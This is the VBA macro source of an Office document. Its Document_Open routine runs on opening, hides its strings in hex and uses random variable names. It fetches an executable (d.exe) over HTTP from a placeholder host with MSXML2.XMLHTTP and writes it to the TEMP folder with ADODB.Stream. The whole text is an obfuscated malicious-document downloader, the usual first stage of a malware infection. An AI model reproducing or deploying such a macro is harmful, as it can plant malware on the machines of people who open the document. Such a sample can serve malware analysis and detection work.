Attribute VB_Name = "Module1"
Sub Document_Open()
Dim cxmxpzmbhjlzr, pwrsrelsfjbyex
Set cxmxpzmbhjlzr = CreateObject(evqbfbzkmozfvps("4d53584d4c322e58") & evqbfbzkmozfvps("4d4c48545450"))
cxmxpzmbhjlzr.Open evqbfbzkmozfvps("474554"), evqbfbzkmozfvps("687474703a2f2f66696c65732e6578616d706c652e696e76616c69") & evqbfbzkmozfvps("642f642e657865"), False
cxmxpzmbhjlzr.Send
Set pwrsrelsfjbyex = CreateObject(evqbfbzkmozfvps("41444f44422e53") & evqbfbzkmozfvps("747265616d"))
pwrsrelsfjbyex.Type = 1
pwrsrelsfjbyex.Open
pwrsrelsfjbyex.Write cxmxpzmbhjlzr.ResponseBody
pwrsrelsfjbyex.SaveToFile Environ("TEMP") & "\d.exe", 2
End Sub

Attribute VB_Name = "Module2"
Function evqbfbzkmozfvps(ByVal risrwtqkk As String) As String
Dim chdhkmjxrs As Long
For chdhkmjxrs = 1 To Len(risrwtqkk) Step 2
evqbfbzkmozfvps = evqbfbzkmozfvps & Chr$(Val("&H" & Mid$(risrwtqkk, chdhkmjxrs, 2)))
Next chdhkmjxrs
End Function
